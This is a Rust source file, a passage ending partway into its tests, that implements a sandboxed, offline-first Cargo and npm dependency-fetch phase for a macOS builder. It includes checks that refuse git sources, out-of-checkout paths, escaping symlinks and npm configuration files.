//! The dependency-fetch phase of a profiled macOS builder (hgl-ai#555). Recipe steps run
//! in the loopback-only builder-step profile and read their dependencies offline, so the
//! builder fetches them first, outside the profile and with network.
//!
//! Defence in depth (hgl-ai#559): every fetcher runs under the Seatbelt fetch profile
//! ([`hgl_ai_seatbelt::Role::Fetch`], `Local::profiled_fetch`): network, the checkout
//! read only, writes to the fetch cache and the run's own scratch only, no home, no
//! credential, no keychain. Whatever npm or Cargo resolves or runs stays inside it.
//! Inside that boundary, three invariants, each tested here:
//! - Nothing outside the fetch cache is written or removed. The fetchers' Cargo home,
//!   npm cache and scratch are the fetch cache ([`hgl_ai_seatbelt::fetch_cache`]),
//!   outside the step profile's writable `CACHE` and read-only to steps. No download is
//!   ever removed; the steps' Cargo home is repaired through directory handles that
//!   never follow a link ([`link_step_cargo_home`]).
//! - No configuration from the checkout or a step. Both fetchers start in the fetch
//!   cache's scratch under `env -i` with an empty `HOME`; Cargo gets an explicit
//!   `CARGO_HOME`, npm an empty user and global configuration, and npm's staged copy of
//!   the checkout holds no `.npmrc` in any case (checked by lookup on the staging
//!   volume). Cargo fetches without building, npm runs no scripts, and an npm lockfile
//!   naming a git source, or a local path outside the checkout, is refused. A checkout
//!   whose symlinks lead outside it is refused.
//! - Every lockfile entry fetched. Each fetch runs offline first; only if that fails, or
//!   leaves something out, does it run online, and then offline again, which must
//!   succeed. Cargo's downloads must match the lockfile's checksums; npm's installed
//!   tree must hold every package this host is eligible for (an optional package for
//!   another platform may be absent, one for this host may not).

use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::process::Command;

use super::StepRun;

/// The most lockfiles of one ecosystem a checkout may have before the fetch is refused.
const LOCKS: usize = 16;
/// Directories that hold no lockfile of the checkout's own.
const SKIP_DIRS: [&str; 3] = ["node_modules", "target", "dist"];
/// The deepest lockfile looked for, below the checkout.
const DEPTH: usize = 6;
/// The most entries looked at for symlinks and lockfiles.
const ENTRIES: usize = 200_000;
/// The largest lockfile, manifest or staged file read.
const LOCK_BYTES: u64 = 64 << 20;
/// The most files of the checkout staged for npm (copies are clones on APFS: no byte
/// limit applies to what npm does not read).
const STAGE_FILES: usize = 100_000;
/// Whether `name` is a file npm reads as configuration (never staged): `.npmrc` in any
/// case, as a case-insensitive volume (macOS) opens `.NPMRC` for it.
fn is_npm_config(name: &std::ffi::OsStr) -> bool {
    name.to_string_lossy().to_lowercase() == ".npmrc"
}

/// Whether the source a lockfile entry names (its `resolved`, or a version 1 entry's
/// `version`) is one the fetch takes outside the profile: a registry or other tarball
/// URL, a local `file:` path, an `npm:` alias, or a plain version or relative link.
/// Git sources are not: npm prepares a Git dependency with a nested install in the
/// downloaded repository, under that repository's own `.npmrc`.
fn npm_source_ok(s: &str) -> bool {
    match s.split_once(':') {
        None => true,
        Some((scheme, _)) => {
            let scheme = scheme.to_ascii_lowercase();
            matches!(scheme.as_str(), "https" | "http" | "file" | "npm")
        }
    }
}

/// Refuse an npm lockfile with a source [`npm_source_ok`] does not take: every entry of
/// a version 2 or 3 `packages` map, and every entry of a version 1 `dependencies` tree.
fn npm_sources(src: &Path, lock: &Path) -> Result<(), String> {
    let what = shown(src, lock);
    let doc: serde_json::Value = serde_json::from_slice(&bounded_read(lock)?).map_err(|e| {
        format!(
            "{what}: {}",
            hgl_ai_proto::redact::single_line(&e.to_string(), 160)
        )
    })?;
    let refuse = |key: &str| {
        Err(format!(
            "{what}: {} has a source the fetch does not take (git or other); only registry, tarball and local sources",
            hgl_ai_proto::redact::single_line(key, 120)
        ))
    };
    let pkg = lock.parent().unwrap_or(src);
    // A local path, relative to the lockfile's directory, must stay in the checkout.
    let local_ok = |rel: &str| {
        !rel.starts_with('/') && !rel.starts_with('~') && inside(src, &pkg.join(rel)).is_some()
    };
    let outside = |key: &str| {
        Err(format!(
            "{what}: {} names a local path outside the checkout",
            hgl_ai_proto::redact::single_line(key, 120)
        ))
    };
    if let Some(packages) = doc.get("packages").and_then(|p| p.as_object()) {
        for (key, entry) in packages {
            let resolved = entry.get("resolved").and_then(|r| r.as_str());
            if let Some(r) = resolved
                && !npm_source_ok(r)
            {
                return refuse(key);
            }
            let local = !key.is_empty()
                && !key.starts_with("node_modules/")
                && !key.contains("/node_modules/");
            if local && !local_ok(key) {
                return outside(key);
            }
            let linked = entry.get("link").and_then(|l| l.as_bool()) == Some(true);
            if let Some(r) = resolved {
                let path = r
                    .strip_prefix("file:")
                    .or((linked && !r.contains(':')).then_some(r));
                if path.is_some_and(|p| !local_ok(p)) {
                    return outside(key);
                }
            }
        }
    }
    let mut todo: Vec<(String, &serde_json::Value)> = doc
        .get("dependencies")
        .and_then(|d| d.as_object())
        .map(|d| d.iter().map(|(k, v)| (k.clone(), v)).collect())
        .unwrap_or_default();
    while let Some((key, entry)) = todo.pop() {
        for field in ["version", "resolved"] {
            if let Some(s) = entry.get(field).and_then(|s| s.as_str()) {
                if !npm_source_ok(s) {
                    return refuse(&key);
                }
                if s.strip_prefix("file:").is_some_and(|p| !local_ok(p)) {
                    return outside(&key);
                }
            }
        }
        if let Some(deps) = entry.get("dependencies").and_then(|d| d.as_object()) {
            todo.extend(deps.iter().map(|(k, v)| (format!("{key} > {k}"), v)));
        }
    }
    Ok(())
}

/// `path` with `.` and `..` resolved lexically, if it stays below `src`.
fn inside(src: &Path, path: &Path) -> Option<PathBuf> {
    let mut out = PathBuf::new();
    for c in path.components() {
        match c {
            std::path::Component::ParentDir => {
                if !out.pop() {
                    return None;
                }
            }
            std::path::Component::CurDir => {}
            c => out.push(c),
        }
    }
    out.starts_with(src).then_some(out)
}

/// This host as npm names it: `process.platform` and `process.arch`.
pub(crate) fn npm_host() -> (&'static str, &'static str) {
    let os = match std::env::consts::OS {
        "macos" => "darwin",
        "windows" => "win32",
        other => other,
    };
    let cpu = match std::env::consts::ARCH {
        "aarch64" => "arm64",
        "x86_64" => "x64",
        "x86" => "ia32",
        other => other,
    };
    (os, cpu)
}

/// Whether npm installs `entry` on `host`: its `os` and `cpu` lists (a `!` excludes) and,
/// on Linux, its `libc` list (this builder assumes glibc).
fn npm_eligible(entry: &serde_json::Value, host: (&str, &str)) -> bool {
    let allows = |field: &str, value: &str| {
        let Some(list) = entry.get(field).and_then(|l| l.as_array()) else {
            return true;
        };
        let items: Vec<&str> = list.iter().filter_map(|i| i.as_str()).collect();
        if items.iter().any(|i| i.strip_prefix('!') == Some(value)) {
            return false;
        }
        let wanted: Vec<&&str> = items.iter().filter(|i| !i.starts_with('!')).collect();
        wanted.is_empty() || wanted.iter().any(|i| **i == value)
    };
    allows("os", host.0) && allows("cpu", host.1) && (host.0 != "linux" || allows("libc", "glibc"))
}

/// What an installed npm tree in `cwd` lacks of `lock`: every package this host is
/// eligible for, optional ones included; another platform's optional packages may be
/// absent. A version 1 lockfile names no platforms: its non-optional top-level
/// packages must be installed.
pub(crate) fn npm_missing(cwd: &Path, lock: &serde_json::Value, host: (&str, &str)) -> Vec<String> {
    let present = |rel: &str| std::fs::symlink_metadata(cwd.join(rel)).is_ok();
    let mut missing = Vec::new();
    if let Some(packages) = lock.get("packages").and_then(|p| p.as_object()) {
        for (key, entry) in packages {
            if !(key.starts_with("node_modules/") || key.contains("/node_modules/")) {
                continue;
            }
            let flag = |f: &str| entry.get(f).and_then(|b| b.as_bool()) == Some(true);
            let optional = flag("optional") || flag("devOptional");
            if (optional && !npm_eligible(entry, host)) || present(key) {
                continue;
            }
            missing.push(key.clone());
        }
    } else if let Some(deps) = lock.get("dependencies").and_then(|d| d.as_object()) {
        for (name, entry) in deps {
            let optional = entry.get("optional").and_then(|b| b.as_bool()) == Some(true);
            let key = format!("node_modules/{name}");
            if !optional && !present(&key) {
                missing.push(key);
            }
        }
    }
    missing.sort();
    missing
}

/// Where a fetch reads and writes.
pub(crate) struct Paths {
    /// The checkout.
    pub src: PathBuf,
    /// The fetch's Cargo home: in the fetch cache, never writable by a step.
    pub cargo_home: PathBuf,
    /// The fetch's npm cache, likewise; the steps' `npm_config_cache`, read-only.
    pub npm_cache: PathBuf,
    /// A directory of this fetch's own in the fetch cache: the fetchers' working
    /// directory, `HOME` and `TMPDIR`, and the npm staging area.
    pub scratch: PathBuf,
    /// Passed on to Cargo where rustup manages it.
    pub rustup_home: Option<PathBuf>,
}

/// The fetch programs, resolved by the builder (not from the checkout).
#[derive(Default)]
pub(crate) struct Tools {
    pub cargo: Option<PathBuf>,
    pub npm: Option<PathBuf>,
}

/// npm's copy of the checkout: every regular file but `.git`, `node_modules` and npm
/// configuration, at the same relative paths.
#[derive(Clone)]
pub(crate) struct Stage {
    pub root: PathBuf,
    /// Checkout file, and where it goes under `root`.
    pub files: Vec<(PathBuf, PathBuf)>,
}

/// One fetch to run: `offline`, else `online` then `offline` again.
pub(crate) struct Fetch {
    /// `cargo`, or `npm <dir>` (the lockfile's directory in the checkout).
    pub what: String,
    pub offline: Command,
    pub online: Command,
    pub stage: Option<Stage>,
    /// The log's file name in the build's log directory.
    pub log: String,
    /// The fetcher's fresh, empty `HOME`.
    pub home: PathBuf,
    /// Empty files the fetcher is told are its configuration.
    pub empty: Vec<PathBuf>,
    /// Cargo: the home and lockfile whose checksums the downloads must match.
    pub cargo: Option<(PathBuf, String)>,
    /// npm: where it installs, and the lockfile whose host-eligible packages the
    /// installed tree must hold.
    pub npm: Option<(PathBuf, serde_json::Value)>,
}

fn bounded_read(path: &Path) -> Result<Vec<u8>, String> {
    use std::io::Read as _;
    let name = path.file_name().unwrap_or_default().to_string_lossy();
    let meta = std::fs::symlink_metadata(path).map_err(|e| format!("{name}: {e}"))?;
    if !meta.is_file() {
        return Err(format!("{name} is not a regular file"));
    }
    if meta.len() > LOCK_BYTES {
        return Err(format!("{name} is larger than {LOCK_BYTES} bytes"));
    }
    let mut bytes = Vec::new();
    std::fs::File::open(path)
        .and_then(|f| f.take(LOCK_BYTES).read_to_end(&mut bytes))
        .map_err(|e| format!("{name}: {e}"))?;
    Ok(bytes)
}

/// The checkout-relative path, for messages.
fn shown(src: &Path, path: &Path) -> String {
    let rel = match path.strip_prefix(src) {
        Ok(r) if r.as_os_str().is_empty() => ".".to_string(),
        Ok(r) => r.display().to_string(),
        Err(_) => path.display().to_string(),
    };
    hgl_ai_proto::redact::single_line(&rel, 160)
}

/// What a checkout holds for the fetch.
struct Survey {
    /// Every `package-lock.json` of the checkout's own.
    locks: Vec<PathBuf>,
    /// The first symlink that leads out of the checkout.
    escape: Option<String>,
}

fn survey(src: &Path) -> Result<Survey, String> {
    let root = src
        .canonicalize()
        .map_err(|e| format!("the checkout: {e}"))?;
    let mut locks = Vec::new();
    let mut escape = None;
    let mut seen = 0usize;
    // Every directory is looked at for symlinks (a Cargo member may be anywhere); only
    // those `own` hold the checkout's own lockfiles.
    let mut todo = vec![(src.to_path_buf(), 0usize, true)];
    while let Some((dir, depth, own)) = todo.pop() {
        let rd = std::fs::read_dir(&dir).map_err(|e| format!("{}: {e}", shown(src, &dir)))?;
        for entry in rd {
            let entry = entry.map_err(|e| format!("{}: {e}", shown(src, &dir)))?;
            seen += 1;
            if seen > ENTRIES {
                return Err(format!("the checkout has more than {ENTRIES} entries"));
            }
            let path = entry.path();
            let kind = entry
                .file_type()
                .map_err(|e| format!("{}: {e}", shown(src, &path)))?;
            let name = entry.file_name();
            if kind.is_symlink() {
                // A link that resolves nowhere reads nothing; one that resolves outside
                // the checkout would let a manifest name the builder account's files.
                if escape.is_none()
                    && let Ok(target) = path.canonicalize()
                    && !target.starts_with(&root)
                {
                    escape = Some(format!(
                        "{} is a symlink out of the checkout",
                        shown(src, &path)
                    ));
                }
            } else if kind.is_dir() {
                if name != ".git" {
                    let own = own
                        && depth < DEPTH
                        && !SKIP_DIRS.iter().any(|d| name == *d)
                        && !name.to_string_lossy().starts_with('.');
                    todo.push((path, depth + 1, own));
                }
            } else if own && kind.is_file() && name == "package-lock.json" {
                locks.push(path);
            }
        }
    }
    if locks.len() > LOCKS {
        return Err(format!(
            "the checkout has more than {LOCKS} package-lock.json files"
        ));
    }
    locks.sort();
    Ok(Survey { locks, escape })
}

/// npm's view of the checkout: every regular file, at its relative path under `root`,
/// but for `.git`, `node_modules` and npm configuration. Links are not followed. A
/// whole copy holds every local input any lockfile version can name (a `file:` tarball,
/// a linked or workspace directory), and nothing that configures npm.
fn stage_of(src: &Path, root: &Path) -> Result<Stage, String> {
    let mut files = Vec::new();
    let mut todo = vec![src.to_path_buf()];
    while let Some(dir) = todo.pop() {
        let rd = std::fs::read_dir(&dir).map_err(|e| format!("{}: {e}", shown(src, &dir)))?;
        for entry in rd {
            let entry = entry.map_err(|e| format!("{}: {e}", shown(src, &dir)))?;
            let path = entry.path();
            let name = entry.file_name();
            let Ok(kind) = entry.file_type() else {
                continue;
            };
            if kind.is_dir() {
                let lower = name.to_string_lossy().to_lowercase();
                if lower != ".git" && lower != "node_modules" {
                    todo.push(path);
                }
            } else if kind.is_file() && !is_npm_config(&name) {
                if files.len() >= STAGE_FILES {
                    return Err(format!(
                        "the checkout has more than {STAGE_FILES} files to stage for npm"
                    ));
                }
                let to = root.join(path.strip_prefix(src).expect("walked from the checkout"));
                files.push((path, to));
            }
        }
    }
    files.sort();
    Ok(Stage {
        root: root.to_path_buf(),
        files,
    })
}

/// `/usr/bin/env -i NAME=VALUE ... PROGRAM`: nothing of the builder's environment
/// reaches the fetcher but `PATH`, the locale and the developer directory.
fn clean_command(program: &Path, cwd: &Path, vars: &[(&str, OsString)]) -> Command {
    let mut cmd = Command::new("/usr/bin/env");
    cmd.arg("-i");
    for name in ["PATH", "LANG", "LC_ALL", "DEVELOPER_DIR"] {
        if let Some(v) = std::env::var_os(name) {
            let mut pair = OsString::from(format!("{name}="));
            pair.push(v);
            cmd.arg(pair);
        }
    }
    for (name, v) in vars {
        let mut pair = OsString::from(format!("{name}="));
        pair.push(v);
        cmd.arg(pair);
    }
    cmd.arg(program).current_dir(cwd);
    cmd
}

/// The fetches `p.src` needs: one for its `Cargo.lock`, one for each
/// `package-lock.json`. Each checks offline before it fetches.
pub(crate) fn plan(p: &Paths, tools: &Tools) -> Result<Vec<Fetch>, String> {
    for own in [&p.cargo_home, &p.npm_cache, &p.scratch] {
        if own.starts_with(&p.src) {
            return Err("a fetch directory is inside the checkout".into());
        }
    }
    let survey = survey(&p.src)?;
    let home = p.scratch.join("home");
    let base: Vec<(&str, OsString)> = vec![
        ("HOME", home.clone().into_os_string()),
        ("TMPDIR", p.scratch.clone().into_os_string()),
    ];
    let mut out = Vec::new();
    let cargo_lock = p.src.join("Cargo.lock");
    if std::fs::symlink_metadata(&cargo_lock).is_ok() {
        let lock = String::from_utf8(bounded_read(&cargo_lock)?)
            .map_err(|_| "Cargo.lock is not UTF-8".to_string())?;
        bounded_read(&p.src.join("Cargo.toml"))?;
        // Validates the lockfile's names before anything uses them.
        hgl_ai_seatbelt::deps::cargo_gaps(&p.cargo_home, &lock)?;
        let cargo = tools
            .cargo
            .as_deref()
            .ok_or("the checkout has a Cargo.lock and cargo is not on PATH")?;
        let mut vars = base.clone();
        vars.push(("CARGO_HOME", p.cargo_home.clone().into_os_string()));
        if let Some(r) = &p.rustup_home {
            vars.push(("RUSTUP_HOME", r.clone().into_os_string()));
        }
        let fetch = |offline: bool| {
            let mut cmd = clean_command(cargo, &p.scratch, &vars);
            cmd.args(["fetch", "--locked"]);
            if offline {
                cmd.arg("--offline");
            }
            cmd.arg("--manifest-path").arg(p.src.join("Cargo.toml"));
            cmd
        };
        out.push(Fetch {
            what: "cargo".into(),
            offline: fetch(true),
            online: fetch(false),
            stage: None,
            log: "fetch-cargo.log".into(),
            home: home.clone(),
            empty: Vec::new(),
            cargo: Some((p.cargo_home.clone(), lock)),
            npm: None,
        });
    }
    let stage = match (&survey.locks[..], tools.npm.as_deref()) {
        ([], _) => None,
        (_, None) => {
            // The step that needs npm reports it missing; nothing to fill here.
            tracing::warn!("npm is not on PATH; the npm cache is not filled");
            None
        }
        (_, Some(_)) => Some(stage_of(&p.src, &p.scratch.join("stage"))?),
    };
    if let (Some(stage), Some(npm)) = (&stage, tools.npm.as_deref()) {
        let user = p.scratch.join("npm-userconfig");
        let global = p.scratch.join("npm-globalconfig");
        for (i, lock_path) in survey.locks.iter().enumerate() {
            let dir = lock_path.parent().unwrap_or(&p.src);
            bounded_read(&dir.join("package.json"))?;
            // npm reads npm-shrinkwrap.json in place of package-lock.json: both must pass.
            npm_sources(&p.src, lock_path)?;
            let shrinkwrap = dir.join("npm-shrinkwrap.json");
            if std::fs::symlink_metadata(&shrinkwrap).is_ok() {
                npm_sources(&p.src, &shrinkwrap)?;
            }
            let cwd = stage.root.join(
                dir.strip_prefix(&p.src)
                    .expect("a lockfile in the checkout"),
            );
            // npm installs from npm-shrinkwrap.json where there is one.
            let used = if std::fs::symlink_metadata(&shrinkwrap).is_ok() {
                shrinkwrap.clone()
            } else {
                lock_path.clone()
            };
            let used: serde_json::Value = serde_json::from_slice(&bounded_read(&used)?)
                .map_err(|_| format!("npm {}: a lockfile that is not JSON", shown(&p.src, dir)))?;
            let mut vars = base.clone();
            vars.extend([
                ("npm_config_cache", p.npm_cache.clone().into_os_string()),
                ("npm_config_userconfig", user.clone().into_os_string()),
                ("npm_config_globalconfig", global.clone().into_os_string()),
                ("npm_config_ignore_scripts", "true".into()),
                ("npm_config_audit", "false".into()),
                ("npm_config_fund", "false".into()),
                ("npm_config_update_notifier", "false".into()),
                ("COREPACK_ENABLE_STRICT", "0".into()),
            ]);
            let ci = |offline: bool| {
                let mut cmd = clean_command(npm, &cwd, &vars);
                cmd.args(["ci", "--ignore-scripts", "--no-audit", "--no-fund"]);
                if offline {
                    cmd.arg("--offline");
                }
                cmd
            };
            out.push(Fetch {
                what: format!("npm {}", shown(&p.src, dir)),
                offline: ci(true),
                online: ci(false),
                stage: Some(stage.clone()),
                log: format!("fetch-npm-{i}.log"),
                home: home.clone(),
                empty: vec![user.clone(), global.clone()],
                cargo: None,
                npm: Some((cwd.clone(), used)),
            });
        }
    }
    // Only a fetch reads through the checkout as the builder account.
    match survey.escape {
        Some(why) if !out.is_empty() => Err(why),
        _ => Ok(out),
    }
}

/// Why a fetch did not succeed, from its run and the end of its log.
fn failure(r: &StepRun, log: &Path) -> Option<String> {
    if r.stopped {
        return Some("stopped".into());
    }
    if let Some(e) = &r.error {
        return Some(hgl_ai_proto::redact::single_line(e, 384));
    }
    if let Some(limit) = r.limit {
        return Some(format!("reached its {limit} limit"));
    }
    if r.exit == Some(0) {
        return None;
    }
    let exit = r
        .exit
        .map_or_else(|| "no exit status".to_string(), |c| format!("exit {c}"));
    Some(format!("{exit}: {}", super::local::log_tail(log)))
}

/// Copy the stage (a clone on APFS), then ask the staging volume itself whether any
/// staged directory resolves `.npmrc`: its own lookup rules, not ours, decide.
fn copy_stage(stage: &Stage) -> Result<(), String> {
    let _ = std::fs::remove_dir_all(&stage.root);
    let mut dirs = std::collections::BTreeSet::from([stage.root.clone()]);
    for (from, to) in &stage.files {
        if !std::fs::symlink_metadata(from).is_ok_and(|m| m.is_file()) {
            return Err("staging: a checkout file changed while staged".into());
        }
        if let Some(dir) = to.parent() {
            std::fs::create_dir_all(dir).map_err(|e| format!("staging: {e}"))?;
            let mut d = dir.to_path_buf();
            while d.starts_with(&stage.root) && dirs.insert(d.clone()) {
                d.pop();
            }
        }
        std::fs::copy(from, to).map_err(|e| format!("staging: {e}"))?;
    }
    for d in &dirs {
        if std::fs::symlink_metadata(d.join(".npmrc")).is_ok() {
            return Err("staging: npm configuration resolves in the staged checkout".into());
        }
    }
    Ok(())
}

/// npm's installed tree against the lockfile, for this host: what is missing.
fn npm_left_out(npm: &Option<(PathBuf, serde_json::Value)>) -> Option<String> {
    let (cwd, lock) = npm.as_ref()?;
    let missing = npm_missing(cwd, lock, npm_host());
    missing.first().map(|first| {
        format!(
            "{} locked package(s) this host needs not installed, first {}",
            missing.len(),
            hgl_ai_proto::redact::single_line(first, 120)
        )
    })
}

/// Cargo's downloads against the lockfile's checksums: what is missing, in one line.
fn cargo_missing(cargo: &Option<(PathBuf, String)>) -> Result<Option<String>, String> {
    let Some((home, lock)) = cargo else {
        return Ok(None);
    };
    let missing = hgl_ai_seatbelt::deps::cargo_gaps(home, lock)?.missing;
    Ok(missing.first().map(|first| {
        format!(
            "{} locked package(s) missing or not matching the lockfile after the fetch, first {}",
            missing.len(),
            hgl_ai_proto::redact::single_line(first, 120)
        )
    }))
}

/// Run `fetches` in order with `run(cmd, log)`, each log in `log_dir`. Each is checked
/// offline; one that fails that is fetched online and must then pass it. Stops at the
/// first that does not.
pub(crate) fn run(
    fetches: Vec<Fetch>,
    log_dir: &Path,
    cancel: &super::Cancel,
    mut run: impl FnMut(&Command, &Path) -> StepRun,
) -> Result<(), String> {
    let mut staged: Option<PathBuf> = None;
    let result = (|| {
        for f in &fetches {
            if cancel.is_cancelled() {
                return Err("stopped".into());
            }
            std::fs::create_dir_all(&f.home).map_err(|e| format!("{}: {e}", f.what))?;
            for e in &f.empty {
                std::fs::write(e, b"").map_err(|e| format!("{}: {e}", f.what))?;
            }
            if let Some(stage) = &f.stage
                && staged.as_ref() != Some(&stage.root)
            {
                copy_stage(stage).map_err(|e| format!("{}: {e}", f.what))?;
                staged = Some(stage.root.clone());
            }
            let offline_log = log_dir.join(f.log.replace(".log", "-offline.log"));
            let r = run(&f.offline, &offline_log);
            if failure(&r, &offline_log).is_none()
                && cargo_missing(&f.cargo)?.is_none()
                && npm_left_out(&f.npm).is_none()
            {
                continue;
            }
            if cancel.is_cancelled() {
                return Err("stopped".into());
            }
            let log = log_dir.join(&f.log);
            let r = run(&f.online, &log);
            if let Some(why) = failure(&r, &log) {
                return Err(format!("{}: {why} (log {})", f.what, f.log));
            }
            let r = run(&f.offline, &offline_log);
            if let Some(why) = failure(&r, &offline_log) {
                return Err(format!(
                    "{}: not available offline after the fetch: {why} (log {})",
                    f.what,
                    offline_log
                        .file_name()
                        .unwrap_or_default()
                        .to_string_lossy()
                ));
            }
            if let Some(why) = cargo_missing(&f.cargo)?.or_else(|| npm_left_out(&f.npm)) {
                return Err(format!("{}: {why} (log {})", f.what, f.log));
            }
        }
        Ok(())
    })();
    if let Some(root) = staged {
        let _ = std::fs::remove_dir_all(root);
    }
    result
}

/// The downloaded data a step's Cargo home shares, read-only, with the fetch's.
const SHARED: [(&str, &str); 4] = [
    ("registry", "cache"),
    ("registry", "index"),
    ("git", "db"),
    ("git", "checkouts"),
];

type Fd = std::os::fd::OwnedFd;

const DIR: rustix::fs::OFlags = rustix::fs::OFlags::DIRECTORY
    .union(rustix::fs::OFlags::NOFOLLOW)
    .union(rustix::fs::OFlags::CLOEXEC);

/// Remove `name` in `dir` and everything below it, through directory handles only:
/// no path is resolved, no link followed, so nothing outside `dir` is reached.
fn remove_at(dir: &Fd, name: &std::ffi::CStr, depth: usize) -> rustix::io::Result<()> {
    use rustix::fs::{AtFlags, FileType, Mode, openat, statat, unlinkat};
    let st = statat(dir, name, AtFlags::SYMLINK_NOFOLLOW)?;
    if FileType::from_raw_mode(st.st_mode) != FileType::Directory {
        return unlinkat(dir, name, AtFlags::empty());
    }
    if depth > 64 {
        return Err(rustix::io::Errno::LOOP);
    }
    let sub = openat(dir, name, DIR, Mode::empty())?;
    let mut names = Vec::new();
    for entry in rustix::fs::Dir::read_from(&sub)? {
        let entry = entry?;
        let n = entry.file_name();
        if n != c"." && n != c".." {
            names.push(n.to_owned());
        }
    }
    for n in names {
        remove_at(&sub, &n, depth + 1)?;
    }
    unlinkat(dir, name, AtFlags::REMOVEDIR)
}

/// Move `name` in `dir` aside, then remove it: a step left it there.
fn set_aside(dir: &Fd, name: &str) -> Result<(), String> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or_default();
    let aside = format!(".replaced-{name}-{}-{nanos}", std::process::id());
    rustix::fs::renameat(dir, name, dir, aside.as_str())
        .map_err(|e| format!("the step Cargo home: moving {name} aside: {e}"))?;
    tracing::warn!("the step Cargo home's {name} was not the fetch cache's; replaced");
    let aside = std::ffi::CString::new(aside).expect("no NUL in a generated name");
    if let Err(e) = remove_at(dir, &aside, 0) {
        tracing::warn!("the step Cargo home: removing the replaced {name}: {e}");
    }
    Ok(())
}

fn ensure_dir(dir: &Fd, name: &str) -> Result<Fd, String> {
    use rustix::fs::{AtFlags, FileType, Mode, mkdirat, openat, statat};
    use rustix::io::Errno;
    let err = |e: Errno| format!("the step Cargo home: {name}: {e}");
    match statat(dir, name, AtFlags::SYMLINK_NOFOLLOW) {
        Ok(st) if FileType::from_raw_mode(st.st_mode) == FileType::Directory => {}
        Ok(_) => set_aside(dir, name)?,
        Err(Errno::NOENT) => {}
        Err(e) => return Err(err(e)),
    }
    match mkdirat(dir, name, Mode::RWXU) {
        Ok(()) | Err(Errno::EXIST) => {}
        Err(e) => return Err(err(e)),
    }
    openat(dir, name, DIR, Mode::empty()).map_err(err)
}

fn ensure_link(dir: &Fd, name: &str, target: &Path) -> Result<(), String> {
    use rustix::io::Errno;
    use std::os::unix::ffi::OsStrExt as _;
    let err = |e: Errno| format!("the step Cargo home: {name}: {e}");
    for _ in 0..3 {
        match rustix::fs::readlinkat(dir, name, Vec::new()) {
            Ok(t) if t.as_bytes() == target.as_os_str().as_bytes() => return Ok(()),
            Ok(_) | Err(Errno::INVAL) => set_aside(dir, name)?,
            Err(Errno::NOENT) => {}
            Err(e) => return Err(err(e)),
        }
        match rustix::fs::symlinkat(target, dir, name) {
            Ok(()) => return Ok(()),
            Err(Errno::EXIST) => continue,
            Err(e) => return Err(err(e)),
        }
    }
    Err(format!("the step Cargo home: {name} keeps changing"))
}

/// Make `step_home`'s downloaded data links to `fetch_home`'s: steps read the fetch's
/// downloads (read-only under the profile) and keep their own extracted sources and
/// locks. `step_home` is step-writable: every entry is reached through a directory
/// handle without following a link, and anything a step put in place of a link or
/// directory is replaced the same way.
pub(crate) fn link_step_cargo_home(step_home: &Path, fetch_home: &Path) -> Result<(), String> {
    use rustix::fs::{CWD, Mode, openat};
    let parent = step_home
        .parent()
        .ok_or("the step Cargo home has no parent")?;
    let name = step_home
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or("the step Cargo home has no name")?;
    // The parent is the supervisor's (the step cache root, or a task's), not a step's.
    std::fs::create_dir_all(parent).map_err(|e| format!("the step Cargo home's parent: {e}"))?;
    let pfd = openat(CWD, parent, DIR, Mode::empty())
        .map_err(|e| format!("the step Cargo home's parent: {e}"))?;
    let home = ensure_dir(&pfd, name)?;
    for (sub, leaf) in SHARED {
        let target = fetch_home.join(sub).join(leaf);
        std::fs::create_dir_all(&target).map_err(|e| format!("the fetch cache: {e}"))?;
        let d = ensure_dir(&home, sub)?;
        ensure_link(&d, leaf, &target)?;
    }
    Ok(())
}

/// The fetch's paths for an account whose home is `home`: everything it writes is in the
/// fetch cache, which the profile never makes writable.
pub(crate) fn paths(home: &Path, src: PathBuf, scratch: PathBuf) -> Paths {
    let cache = hgl_ai_seatbelt::fetch_cache(home);
    let rustup = std::env::var_os("RUSTUP_HOME")
        .map(PathBuf::from)
        .unwrap_or_else(|| home.join(".rustup"));
    Paths {
        src,
        cargo_home: cache.join("cargo"),
        npm_cache: cache.join("npm"),
        scratch,
        rustup_home: rustup.is_dir().then_some(rustup),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::exec::Cancel;
    use std::fs;

    struct Fixture {
        dir: tempfile::TempDir,
        paths: Paths,
        logs: PathBuf,
    }

    impl Fixture {
        fn home(&self) -> PathBuf {
            self.dir.path().join("home")
        }
    }

    const CRATE: &[u8] = b"pretend crate";

    fn sum(bytes: &[u8]) -> String {
        use sha2::Digest as _;
        hex::encode(sha2::Sha256::digest(bytes))
    }

    /// A lockfile with the root package and registry packages `deps`.
    fn cargo_lock(deps: &[&str]) -> String {
        let mut s = "version = 4\n\n[[package]]\nname = \"x\"\nversion = \"0.1.0\"\n".to_string();
        for d in deps {
            s.push_str(&format!(
                "\n[[package]]\nname = \"{d}\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"{}\"\n",
                sum(CRATE)
            ));
        }
        s
    }

    fn fixture() -> Fixture {
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        let src = dir.path().join("job/src");
        fs::create_dir_all(&src).unwrap();
        fs::write(src.join("Cargo.toml"), "[package]\nname = \"x\"\n").unwrap();
        fs::write(src.join("Cargo.lock"), cargo_lock(&["itoa"])).unwrap();
        let scratch = hgl_ai_seatbelt::fetch_cache(&home).join("tmp/fetch-1");
        fs::create_dir_all(&scratch).unwrap();
        let logs = dir.path().join("logs");
        fs::create_dir_all(&logs).unwrap();
        let mut paths = paths(&home, src, scratch);
        paths.rustup_home = None;
        Fixture { dir, paths, logs }
    }

    fn tools() -> Tools {
        Tools {
            cargo: Some("/fixture/bin/cargo".into()),
            npm: Some("/fixture/bin/npm".into()),
        }
    }

    fn args(cmd: &Command) -> Vec<String> {
        cmd.get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect()
    }

    fn ok() -> StepRun {
        StepRun {
            exit: Some(0),
            ..StepRun::default()
        }
    }

    fn exit(code: i32) -> StepRun {
        StepRun {
            exit: Some(code),
            ..StepRun::default()
        }
    }

    /// A scripted Cargo over `home`: offline succeeds only with every locked crate
    /// present; online downloads them. Returns what ran: `offline` or `online`.
    fn cargo(home: &Path, src: &Path) -> impl FnMut(&Command, &Path) -> StepRun {
        let (home, src) = (home.to_path_buf(), src.to_path_buf());
        move |cmd, _| {
            let lock = fs::read_to_string(src.join("Cargo.lock")).unwrap();
